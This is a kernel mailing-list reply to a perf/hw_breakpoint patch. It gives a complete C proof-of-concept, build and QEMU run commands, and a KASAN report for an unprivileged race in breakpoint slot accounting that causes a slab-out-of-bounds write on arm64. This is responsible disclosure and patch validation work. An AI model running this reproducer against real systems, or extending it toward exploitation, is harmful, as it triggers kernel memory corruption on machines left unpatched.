Authentication-Results: smtp.subspace.kernel.org; arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.128.181
ARC-Seal: i=2; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=pass;
	t=1797356644;
	b=Q6E0zJuRh56ZS1TsjeDugLTeaqsaapKwkQsQPXWEKEQkWn6v08zAVZzMES4UWyfml3W6
	 QxwIG4ELX4An1duZ6LlGtWJQX6ASKW7ejCAhlznjQXuDvA7A8K9xF8Blu7bZGWhBY10vz
	 RX4lsg1fQ0HijhmuudRJG0B1ymBXwXtT3keKycudvKsWft/jO0aZkodeRPhqAsHkvQL1W
	 gVHaO/9lP3v/6di2dzaOe7l22IPotMjSvpkH/Pii1pZ0YspEtTx+gxdmP8wVhERMdC75U
	 4STFzQ5PRcl2rgUHlc6TPKgbYLky4dC7Eblzyrqo0+Z0A9nhNH02/4jH3HODWTYYCBg==
ARC-Message-Signature: i=2; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1797356644;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Gm-Message-State:X-Gm-Gg:X-Received:MIME-Version:References:
	 In-Reply-To:From:Date:X-Gm-Features:Message-ID:Subject:To:Cc:
	 Content-Type;
	bh=CbO5mlLrFlq1eZIWRsfe8rOuZOYcRTcPHHqqI8KK1S0=;
	b=epEUdTP/Zfb1uLrmeHcZFHQinyH5pPKiwnuxbOuIbuAtE4P8l8TfuXLpwWWPMvAFPdke
	 f8EzyxY6Iq4oyF5qf/74dFNIBnESFA0yFKaQqdBynrWRbR9pGs6M782U3HSidYmE6rmu1
	 esaJO2r7MsCmLcoj3kOGJ69LoYxJlveuR2JJ69JvX70Af0XHHVwZA7VgDDknHMNxpsylR
	 VLnApvwHo5lbvbht9+wrFpTG7a8qjia5O9XkGfOD/fc7vl3UWRNWDAQ1BfayCZxdgsTIy
	 QL6YAfBH3M7S9qPUpd3x3NbFBzGwusgcSU4OXANy/PzOr7Bz3OnxRi5n/3YUWtClxWg==
ARC-Authentication-Results: i=2; smtp.subspace.kernel.org; 
	dmarc=pass header.from=gmail.com;
	spf=pass smtp.mailfrom=gmail.com;
	dkim=pass header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=WUg7a3vg;
	arc=pass header.oldest-pass=0 smtp.remote-ip=209.85.128.181
Received: from mail-yw1-f181.google.com (mail-yw1-f181.google.com [209.85.128.181])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id 5438F606A33C
	for <linux-perf-users@vger.kernel.org>; Tue, 15 Dec 2026 17:44:04 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org 5438F606A33C
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=gmail.com
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=gmail.com
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=gmail.com header.i=@gmail.com header.a=rsa-sha256 header.s=20260707 header.b=WUg7a3vg
Received: by mail-yw1-f181.google.com with SMTP id 00721157ae682-8b0ca1ebc8bso11554417b3.2
        for <linux-perf-users@vger.kernel.org>; Tue, 15 Dec 2026 09:44:04 -0800 (PST)
ARC-Seal: i=1; a=rsa-sha256; t=1797356643; cv=none;
        d=google.com; s=arc-20260327;
        b=MyN50cRoHvbnlyEgpYPuDI0Mtsnqaxp/h1iGG3UXybwPna4q3q/4jWWR4YlRk0RmU9
         r6tfdbXuOMWdzW9MbDQDxOyg3n+TpLXEYGnsfnwGcoCCz7Me7+DeEBmLsdKSRJAEKgQQ
         LrobFFo6NsXP8dQiDX7lTK7JlIcS4e89+wseQhP1ukDqO4BNyQ/fhGUYBX2sSWiZe/ab
         JKMkKeF+Xq51/jnm/zgniEMHPC/06lwwOhBjstnhJMv3CqySkgCEnd0+LJo52WtfL4Na
         psVYKq31q8SaCqXSZIVp35ZyXKC/Itn7bJQj7YzwA+Y53D8BRFnP7S++Wr9+XYgTuvTY
         Lljg==
ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=google.com; s=arc-20260327;
        h=cc:to:subject:message-id:date:from:in-reply-to:references
         :mime-version:dkim-signature;
        bh=CbO5mlLrFlq1eZIWRsfe8rOuZOYcRTcPHHqqI8KK1S0=;
        fh=KZTRoJ5fEoUgo4JWheIP+b8ZVCwrp7AUPWQbgH7QdVc=;
        b=FHwtegtE+qpHJT8lxsQxKudqy4TxaLL+badzB379fNfY6A0UArpbxcZJzp/PBIuh4W
         IUi++H7ms24+wi8zXdxj4HpGq6D+Ira9mjzHUbtF0zHmGzGSc4ENAGYrlVBSlSj0d0wO
         9jzAsQ0rt+kV38n/9QRQ/z25bc7OZUffxIgmNWBV2tp2m72G7egKXCO+jSie/nzLNdta
         EA7doZKCBBfR1RHd1Rwf8oIzzvYyI+BnrZ21enD/6nyFjQiGpHCJG6p6tA4vB5QXRraf
         C/z8pM80TFcCcAQTOjlFTxZLpR4fWc72DWMlS+QXIZjVxHbbUjMru+BgXcKskWIH3Q6r
         RUVQ==;
        darn=vger.kernel.org
ARC-Authentication-Results: i=1; mx.google.com; arc=none
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=gmail.com; s=20260707; t=1797356643; x=1797961443; darn=vger.kernel.org;
        h=content-type:cc:to:subject:message-id:date:from:in-reply-to
         :references:mime-version:from:to:cc:subject:date:message-id:reply-to
         :content-type;
        bh=CbO5mlLrFlq1eZIWRsfe8rOuZOYcRTcPHHqqI8KK1S0=;
        b=WUg7a3vgfdORpsst+/qftWUpFG/RF4VarK+JKUdhnJ5sjZPGW/hrF0n1m3qALt0yN6
         fDbA6deA8kYYsttW8UvLcZ5a9q9d1Q6jijIXctfkl5WMcLXoKVnvJ1bvVmP6quGDd/OD
         9V4jK7q2mMbVDFy/HoBqW8a04h6p5pT0svseE4EgfNxZlZgq3BiSPTwFphaZiZyNQMFo
         ZMj6TLXTyjri+aI7RZh2DbF1FyCIdrucuKsYngbCESZ9aeXNEsTFLl5+8wD65aPQpkbL
         uFTGzIA5P908QLSWRux9WikuhkK4EHE5exyIiADg98Jem2sUGeNVsVItCjwmF1llCIJk
         iYjA==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1797356643; x=1797961443;
        h=content-type:cc:to:subject:message-id:date:from:in-reply-to
         :references:mime-version:x-gm-gg:x-gm-message-state:from:to:cc
         :subject:date:message-id:reply-to:content-type;
        bh=CbO5mlLrFlq1eZIWRsfe8rOuZOYcRTcPHHqqI8KK1S0=;
        b=VwmQHQ7U9Hyu7d75G72MX2/zfp4aJ2uhFZhSPmkh4DDxDPDgADew2g4Ilo2Zml5L/G
         JS+NPkJ0Xf/fMuZ/ko8d6YkLwpb17mfvv6+08uLCoR7vbx9IyBNTdQ5yMNJRTqldtDwt
         G0dVUH4nFOpWwA65OSHrzoMF/gF8kKJTXYMIwNzsr0bghP+bUuM1VFX67nFekzF5gFRi
         qnYsgAtkTxUT+C4gaRqDJW0KcT+/pXsv5UEIL/LaZ7A5HeCZ7PREqnulz9MXs8ax0vus
         t/slWvEtC1UZ4RXZCI4cVn43d/FSkjtdvuMYvsvOKNEhyfyKeNe+pKhKyxBqUogF+L5t
         Mk3w==
X-Gm-Message-State: AB4q+uGDeyI3nBd+Xe+zezuuz7SpDT9QBx60qx8VXXv5wb/+PQgnllEn
	vcy9FRnu0i3M6O3goUEKv1LPLhpMMJURdfAPUwLKraUQuBpG+BEPYF/+xF0Os+JM5RXbJNIYOwP
	KjbpBUJ5d7G+oN+1Y0cVkcN3Zq/tj6Ms=
X-Gm-Gg: AZFdTZeu7FDUfZum/z9ftM/3YPevPhLRsrInIMbf5bOSBm8rs5GRG0OaX1cFoCjIlW/
	2LCWH51gcKmMvEWCawRqKeqcShfhhL9Jg6Y+c4pNCZBUD8p+k1ixaF43y13Dokw7s/A3rycB7Ix
	ddGXXEbYp6QlnueooNaubmb54+P9RCBMu0mnT9sxTPi3uelSNjnkxdsudXQvqatYTadUcsIi1iM
	7+6UMwIWK2GOCiODCbndFN9wnsss+Zio+wOgPjVpqsla7w0ltPJJdTYhv97Kj4sfE+x0L3Z8Fir
	wJSg6ih5DFk6nnSPyV+MpglhZVbIMrjrv2H3inRUjpBL2StD3NWS8j8AzqheL5IGf+4KgzYMg90
	iV0EQ3i90UlMlwhzxbveFGsyV4J5/CZxCBKAmyCnzbFWGARszxCSLSNO5Uj+8VxXY9RGgu+iE5o
	J1p3K8SoOVb5ErGtk=
X-Received: by 2002:a05:690c:e295:20b0:8b5:6584:ae8e with SMTP id
 00721157ae682-8b7a534b810mr10065957b3.6.1797356643130; Tue, 15 Dec 2026
 09:44:03 -0800 (PST)
X-Mailing-List: linux-perf-users@vger.kernel.org
List-Id: <linux-perf-users.vger.kernel.org>
List-Post: <mailto:linux-perf-users@vger.kernel.org>
List-Help: <mailto:linux-perf-users+help@vger.kernel.org>
List-Subscribe: <mailto:linux-perf-users+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:linux-perf-users+unsubscribe@vger.kernel.org>
List-Owner: <mailto:linux-perf-users+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
References: <20261210123103.1212333-2-bestswngs@gmail.com>
In-Reply-To: <20261210123103.1212333-2-bestswngs@gmail.com>
From: Weiming Shi <bestswngs@gmail.com>
Date: Tue, 15 Dec 2026 09:43:27 -0800
X-Gm-Features: Aa3M54rr8JhS5DJDOPTr4aDySQLiDrYk8jJwrH5UkqgVEautIeE8wLmWd8sjb1g
Message-ID: <CANgPUi1p82GheOF0Vc2dFFfFGdyndy=zsPW260LyryQeNEdu_Q@mail.gmail.com>
Subject: Re: [PATCH] perf/hw_breakpoint: Publish attr.bp_type under bp_constraints_lock()
To: Peter Zijlstra <peterz@infradead.org>, Ingo Molnar <mingo@redhat.com>, 
	Arnaldo Carvalho de Melo <acme@kernel.org>, Namhyung Kim <namhyung@kernel.org>, 
	Mark Rutland <mark.rutland@arm.com>, 
	Alexander Shishkin <alexander.shishkin@linux.intel.com>, Jiri Olsa <jolsa@kernel.org>, 
	Ian Rogers <irogers@google.com>, Adrian Hunter <adrian.hunter@intel.com>, 
	James Clark <james.clark@linaro.org>
Cc: linux-perf-users@vger.kernel.org, linux-kernel@vger.kernel.org, 
	Frederic Weisbecker <frederic@kernel.org>, co+ee82944c9f40b611@bugs.sh, 
	Xiang Mei <xmei5@asu.edu>, stable@vger.kernel.org
Content-Type: text/plain; charset="UTF-8"

Hi,

Here is a  reproducer for the breakpoint slot-accounting type
publication race described in the commit message.

The tested kernel was commit fe6ff8d5d675c01793b9f051d16055dd4aa75244
(v7.4-rc5, ARCH=arm64) with:

```
CONFIG_SMP=y
CONFIG_PREEMPT=y
CONFIG_PERF_EVENTS=y
CONFIG_HW_PERF_EVENTS=y
CONFIG_HAVE_HW_BREAKPOINT=y
# CONFIG_HAVE_MIXED_BREAKPOINTS_REGS is not set
CONFIG_KASAN=y
CONFIG_KASAN_GENERIC=y
CONFIG_KASAN_INLINE=y
CONFIG_DEBUG_INFO=y
```

KASAN and DEBUG_INFO produce and decode the report. The vulnerable path
requires an architecture without CONFIG_HAVE_MIXED_BREAKPOINTS_REGS
(such as arm64, where instruction and data breakpoints map to distinct
TYPE_INST and TYPE_DATA slot classes); on x86,
CONFIG_HAVE_MIXED_BREAKPOINTS_REGS=y collapses both classes into index 0
so find_slot_idx() cannot misclassify a stale attr.bp_type. No kernel
source modification or panic_on_warn setting is required.

Dependencies and scheduling setup:

- arm64 Linux guest with at least four online CPUs and architectural
  hardware breakpoints/watchpoints exposed (QEMU -machine virt -cpu max
  exposes 6 BRPs and 4 WRPs);
- gcc (or aarch64-linux-gnu-gcc) and glibc/pthread to build the PoC;
- unprivileged UID/GID 1000 with no capabilities and default
  kernel.perf_event_paranoid = 2 (user-space breakpoints with
  exclude_kernel = 1 require no privileges).

Host command:

```
qemu-system-aarch64 \
    -machine virt -cpu max -smp 4 -m 2G \
    -kernel arch/arm64/boot/Image \
    -initrd initramfs.cpio \
    -append "console=ttyAMA0 earlycon panic_on_warn=0 kasan_multi_shot
rdinit=/init" \
    -nographic -no-reboot -monitor none
```

The tested initramfs runs a statically linked binary as `/init`
(`aarch64-linux-gnu-gcc -O2 -Wall -Wextra -pthread -static -o init poc.c`).
To build and run it inside an existing arm64 guest instead:

```
gcc -O2 -Wall -Wextra -pthread -o poc poc.c
./poc 1000 0 4
```

The reproducer works as follows:

1. When started as PID 1 (or root), it forks a child that drops
   supplementary groups and switches to UID/GID 1000.
2. The target thread records its own TID and opens 3 HW_BREAKPOINT_W
   (TYPE_DATA) watchpoints plus 1 modifiable HW_BREAKPOINT_X (TYPE_INST)
   breakpoint (and 2 extra HW_BREAKPOINT_X breakpoints on the same
   task), leaving 1 free TYPE_DATA slot out of 4.
3. On each attempt, 1 modifier thread pinned to CPU 0 and 4 opener
   threads pinned across CPUs 1..3 synchronize in userspace using atomic
   flags without timed sleeps.
4. The modifier thread calls ioctl(xfd, PERF_EVENT_IOC_MODIFY_ATTRIBUTES)
   to retype xfd from HW_BREAKPOINT_X to HW_BREAKPOINT_W while the
   opener threads call perf_event_open(HW_BREAKPOINT_W, target_tid, -1,
   -1, 0). If an opener enters reserve_bp_slot() after modify_bp_slot()
   commits the TYPE_DATA histogram accounting and drops
   bp_constraints_lock(), but before hw_breakpoint_copy_attr() publishes
   bp->attr.bp_type, task_bp_pinned() skips xfd under its stale
   HW_BREAKPOINT_X type and admits a 5th TYPE_DATA breakpoint for the
   task.
5. A hit is counted only when both an extra HW_BREAKPOINT_W open and the
   X -> W MODIFY_ATTRIBUTES ioctl succeed in the same attempt. Closing
   the extra watchpoint fd then calls bp_slots_histogram_add() with
   old == 5, indexing hist->count[4] one element past the 4-entry
   (kmalloc-16) histogram array.

This is a stochastic race. Across 5 consecutive boots (`./poc 1000 0 4`),
all 5/5 runs hit on attempt 1 or 2 (< 1 second of user test runtime):

```
[*] uid=1000 gid=1000
[*] target tid=72, base=3W+1X, extra_x=2, attempts=1000, openers=4, load=0
[+] HIT attempt=1: 1 extra W event(s), X->W modify succeeded
[+] closing an extra W; vulnerable kernels should report count[4] OOB

BUG: KASAN: slab-out-of-bounds in bp_slots_histogram_add
(include/linux/instrumented.h:112
include/linux/atomic/atomic-instrumented.h:662
kernel/events/hw_breakpoint.c:244)
Write of size 4 at addr fff000000703d410 by task init/72

CPU: 1 UID: 1000 PID: 72 Comm: init Tainted: G        W
7.4.0-rc5-gfe6ff8d5d675 #1 PREEMPT(full)
Call trace:
 show_stack (arch/arm64/kernel/stacktrace.c:503)
 dump_stack_lvl (lib/dump_stack.c:122)
 print_report (mm/kasan/report.c:544)
 kasan_report (mm/kasan/report.c:658)
 kasan_check_range (mm/kasan/generic.c:190 mm/kasan/generic.c:200)
 __kasan_check_write (mm/kasan/shadow.c:38)
 bp_slots_histogram_add (include/linux/instrumented.h:112
include/linux/atomic/atomic-instrumented.h:662
kernel/events/hw_breakpoint.c:244)
 toggle_bp_slot.constprop.0 (kernel/events/hw_breakpoint.c:479)
 __release_bp_slot (kernel/events/hw_breakpoint.c:615)
 bp_perf_event_destroy (kernel/events/hw_breakpoint.c:622
kernel/events/hw_breakpoint.c:943)
 __free_event (kernel/events/core.c:5808)
 _free_event (kernel/events/core.c:5874)
 put_event (kernel/events/core.c:5952)
 perf_event_release_kernel (kernel/events/core.c:6062)
 perf_release (kernel/events/core.c:6072)
 __fput (fs/file_table.c:512)
 fput_close_sync (fs/file_table.c:618)
 __arm64_sys_close (fs/open.c:1574 fs/open.c:1597 fs/open.c:1584 fs/open.c:1584)
 invoke_syscall.constprop.0 (arch/arm64/kernel/syscall.c:35
arch/arm64/kernel/syscall.c:49)
 el0_svc_common.constprop.0 (arch/arm64/kernel/syscall.c:121)
 do_el0_svc (arch/arm64/kernel/syscall.c:140)
 el0_svc (arch/arm64/kernel/entry-common.c:797)
 el0t_64_sync_handler (arch/arm64/kernel/entry-common.c:816)
 el0t_64_sync (arch/arm64/kernel/entry.S:606)

The buggy address belongs to the object at fff000000703d400
 which belongs to the cache kmalloc-16 of size 16
The buggy address is located 0 bytes to the right of
 allocated 16-byte region [fff000000703d400, fff000000703d410)
```

With the patch applied, 10,000 attempts (`./poc 10000 0 4`) complete
with 0 over-commits, 0 warnings, and 0 KASAN reports.

Complete PoC:

```c
/*
 * Build: gcc -O2 -Wall -Wextra -pthread -o poc poc.c
 * Run:   ./poc 1000 0 4
 */
#define _GNU_SOURCE

#include <errno.h>
#include <grp.h>
#include <linux/hw_breakpoint.h>
#include <linux/perf_event.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/reboot.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef PERF_EVENT_IOC_MODIFY_ATTRIBUTES
#define PERF_EVENT_IOC_MODIFY_ATTRIBUTES _IOW('$', 11, struct perf_event_attr *)
#endif

#define BASE_W 3
#define EXTRA_X 2
#define MAX_ATTEMPTS 200000
#ifndef DEFAULT_ATTEMPTS
#define DEFAULT_ATTEMPTS MAX_ATTEMPTS
#endif
#ifndef DEFAULT_LOAD
#define DEFAULT_LOAD 0
#endif
#ifndef DEFAULT_OPENERS
#define DEFAULT_OPENERS 4
#endif

static volatile unsigned long long bp_target __attribute__((aligned(8)));
static atomic_int modifier_go;
static atomic_int opener_go;
static atomic_int modifier_ready;
static atomic_int opener_ready;
static atomic_int modifier_entered;
static atomic_int stop_load;
static int target_tid;
static int modifier_cpu;
static int opener_cpu;
static int online_cpus;

struct modifier_arg {
int fd;
int rc;
int err;
};

struct opener_arg {
int fd;
int err;
int cpu;
};

static void cpu_relax(void)
{
#if defined(__aarch64__)
__asm__ __volatile__("yield" ::: "memory");
#elif defined(__x86_64__) || defined(__i386__)
__asm__ __volatile__("pause" ::: "memory");
#else
atomic_signal_fence(memory_order_seq_cst);
#endif
}

static void pin_cpu(int cpu)
{
cpu_set_t set;

if (cpu < 0)
return;
CPU_ZERO(&set);
CPU_SET(cpu, &set);
if (sched_setaffinity(0, sizeof(set), &set) < 0)
fprintf(stderr, "[!] sched_setaffinity(cpu=%d): %s\n", cpu,
strerror(errno));
}

static void make_attr(struct perf_event_attr *attr, unsigned int bp_type)
{
memset(attr, 0, sizeof(*attr));
attr->size = sizeof(*attr);
attr->type = PERF_TYPE_BREAKPOINT;
attr->bp_type = bp_type;
attr->bp_addr = (uintptr_t)&bp_target;
attr->bp_len = HW_BREAKPOINT_LEN_4;
attr->disabled = 1;
attr->exclude_kernel = 1;
attr->exclude_hv = 1;
}

static int open_bp(unsigned int bp_type, pid_t pid)
{
struct perf_event_attr attr;

make_attr(&attr, bp_type);
return (int)syscall(__NR_perf_event_open, &attr, pid, -1, -1, 0UL);
}

static int modify_bp(int fd, unsigned int bp_type)
{
struct perf_event_attr attr;

make_attr(&attr, bp_type);
return ioctl(fd, PERF_EVENT_IOC_MODIFY_ATTRIBUTES, &attr);
}

static void *modifier_thread(void *opaque)
{
struct modifier_arg *arg = opaque;

pin_cpu(modifier_cpu);
atomic_store_explicit(&modifier_ready, 1, memory_order_release);
while (!atomic_load_explicit(&modifier_go, memory_order_acquire))
cpu_relax();
atomic_store_explicit(&modifier_entered, 1, memory_order_release);
errno = 0;
arg->rc = modify_bp(arg->fd, HW_BREAKPOINT_W);
arg->err = errno;
return NULL;
}

static void *opener_thread(void *opaque)
{
struct opener_arg *arg = opaque;

pin_cpu(arg->cpu);
atomic_fetch_add_explicit(&opener_ready, 1, memory_order_release);
while (!atomic_load_explicit(&opener_go, memory_order_acquire))
cpu_relax();
errno = 0;
arg->fd = open_bp(HW_BREAKPOINT_W, target_tid);
arg->err = errno;
return NULL;
}

static void *load_thread(void *opaque)
{
volatile unsigned long x = (uintptr_t)opaque;

pin_cpu(modifier_cpu);
while (!atomic_load_explicit(&stop_load, memory_order_relaxed)) {
x ^= x + 0x9e3779b97f4a7c15ULL;
x = (x << 7) | (x >> 57);
}
return (void *)x;
}

static void close_fd(int *fd)
{
if (*fd >= 0) {
close(*fd);
*fd = -1;
}
}

static int run_race(int attempts, int load_count, int opener_count)
{
pthread_t load[16];
int wfd[BASE_W] = { -1, -1, -1 };
int xfd = -1;
int xextra[EXTRA_X] = { -1, -1 };
int i, a;

if (load_count > (int)(sizeof(load) / sizeof(load[0])))
load_count = sizeof(load) / sizeof(load[0]);
if (opener_count < 1)
opener_count = 1;
if (opener_count > 16)
opener_count = 16;

atomic_store(&stop_load, 0);
for (i = 0; i < load_count; i++)
if (pthread_create(&load[i], NULL, load_thread,
  (void *)(uintptr_t)i)) {
perror("pthread_create(load)");
return 2;
}

for (i = 0; i < BASE_W; i++) {
wfd[i] = open_bp(HW_BREAKPOINT_W, 0);
if (wfd[i] < 0) {
printf("[-] base W[%d]: %s\n", i, strerror(errno));
goto fail;
}
}
xfd = open_bp(HW_BREAKPOINT_X, 0);
if (xfd < 0) {
printf("[-] base X: %s\n", strerror(errno));
goto fail;
}
for (i = 0; i < EXTRA_X; i++) {
xextra[i] = open_bp(HW_BREAKPOINT_X, 0);
if (xextra[i] < 0)
break;
}
printf("[*] target tid=%d, base=3W+1X, extra_x=%d, attempts=%d,
openers=%d, load=%d\n",
      target_tid, i, attempts, opener_count, load_count);

for (a = 0; a < attempts; a++) {
pthread_t mod_th, open_th[16];
int mod_started = 0;
struct modifier_arg mod = { .fd = xfd, .rc = -1, .err = 0 };
struct opener_arg open_arg[16];
int nopen = 0, hit = 0;

atomic_store(&modifier_go, 0);
atomic_store(&opener_go, 0);
atomic_store(&modifier_ready, 0);
atomic_store(&opener_ready, 0);
atomic_store(&modifier_entered, 0);
for (i = 0; i < opener_count; i++) {
open_arg[i].fd = -1;
open_arg[i].err = 0;
/* Keep all opener threads off the modifier CPU when possible. */
open_arg[i].cpu = online_cpus > 1 ?
1 + (i % (online_cpus - 1)) : 0;
if (pthread_create(&open_th[i], NULL, opener_thread,
  &open_arg[i]))
goto join_fail;
nopen++;
}
if (pthread_create(&mod_th, NULL, modifier_thread, &mod))
goto join_fail;
mod_started = 1;
while (!atomic_load_explicit(&modifier_ready, memory_order_acquire))
cpu_relax();
while (atomic_load_explicit(&opener_ready, memory_order_acquire) <
      nopen)
cpu_relax();

/* The modifier gets a userspace head start, then all already-running
* openers are released together.  No timed sleep is used. */
atomic_store_explicit(&modifier_go, 1, memory_order_release);
while (!atomic_load_explicit(&modifier_entered, memory_order_acquire))
cpu_relax();
atomic_store_explicit(&opener_go, 1, memory_order_release);

pthread_join(mod_th, NULL);
for (i = 0; i < nopen; i++)
pthread_join(open_th[i], NULL);
for (i = 0; i < nopen; i++)
if (open_arg[i].fd >= 0)
hit++;

if (hit && mod.rc == 0) {
printf("[+] HIT attempt=%d: %d extra W event(s), X->W modify succeeded\n",
      a, hit);
printf("[+] closing an extra W; vulnerable kernels should report
count[4] OOB\n");
for (i = 0; i < nopen; i++)
if (open_arg[i].fd >= 0) {
close(open_arg[i].fd);
open_arg[i].fd = -1;
break;
}
for (i = 0; i < nopen; i++)
close_fd(&open_arg[i].fd);
for (i = 0; i < BASE_W; i++)
close_fd(&wfd[i]);
for (i = 0; i < EXTRA_X; i++)
close_fd(&xextra[i]);
close_fd(&xfd);
atomic_store(&stop_load, 1);
for (i = 0; i < load_count; i++)
pthread_join(load[i], NULL);
return 0;
}

for (i = 0; i < nopen; i++)
close_fd(&open_arg[i].fd);
if (mod.rc == 0 && modify_bp(xfd, HW_BREAKPOINT_X) < 0) {
printf("[-] restore X at attempt %d: %s\n", a,
      strerror(errno));
goto fail;
}
if ((a + 1) % 1000 == 0)
printf("[*] attempts=%d (extra=%d, modify=%s)\n", a + 1,
      hit, mod.rc ? strerror(mod.err) : "ok");
continue;

join_fail:
/* Release any threads already created before taking the common cleanup. */
atomic_store(&modifier_go, 1);
atomic_store(&opener_go, 1);
if (mod_started)
pthread_join(mod_th, NULL);
for (i = 0; i < nopen; i++)
pthread_join(open_th[i], NULL);
for (i = 0; i < nopen; i++)
close_fd(&open_arg[i].fd);
goto fail;
}

printf("[-] no hit in %d attempts\n", attempts);
fail:
for (i = 0; i < BASE_W; i++)
close_fd(&wfd[i]);
for (i = 0; i < EXTRA_X; i++)
close_fd(&xextra[i]);
close_fd(&xfd);
atomic_store(&stop_load, 1);
for (i = 0; i < load_count; i++)
pthread_join(load[i], NULL);
return 1;
}

static void child_main(int attempts, int load_count, int opener_count)
{
long ncpu;
int rc;

printf("[*] uid=%d gid=%d\n", getuid(), getgid());
ncpu = sysconf(_SC_NPROCESSORS_ONLN);
if (ncpu < 1)
ncpu = 1;
online_cpus = (int)ncpu;
modifier_cpu = 0;
opener_cpu = ncpu > 1 ? 1 : 0;
pin_cpu(opener_cpu);
target_tid = (int)syscall(SYS_gettid);
rc = run_race(attempts, load_count, opener_count);
printf("[*] race result=%d\n", rc);
fflush(stdout);
_exit(rc);
}

int main(int argc, char **argv)
{
int attempts = DEFAULT_ATTEMPTS;
int load_count = DEFAULT_LOAD;
int opener_count = DEFAULT_OPENERS;
pid_t pid;
int status;

if (argc > 1)
attempts = atoi(argv[1]);
if (argc > 2)
load_count = atoi(argv[2]);
if (argc > 3)
opener_count = atoi(argv[3]);
if (attempts < 1)
attempts = 1;
if (attempts > MAX_ATTEMPTS)
attempts = MAX_ATTEMPTS;
if (load_count < 0)
load_count = 0;
if (opener_count < 1)
opener_count = 1;
setvbuf(stdout, NULL, _IONBF, 0);

if (getpid() == 1) {
mkdir("/proc", 0755);
mkdir("/sys", 0755);
mount("none", "/proc", "proc", 0, NULL);
mount("none", "/sys", "sysfs", 0, NULL);
}

pid = fork();
if (pid == 0) {
if (getuid() == 0 &&
   (setgroups(0, NULL) || setgid(1000) || setuid(1000))) {
perror("drop privileges");
_exit(111);
}
child_main(attempts, load_count, opener_count);
}
if (pid < 0) {
perror("fork");
return 1;
}
waitpid(pid, &status, 0);
printf("[*] child status=%#x\n", status);
if (getpid() == 1) {
sync();
reboot(RB_AUTOBOOT);
}
return WIFEXITED(status) ? WEXITSTATUS(status) : 1;
}
```

Thanks,
Weiming
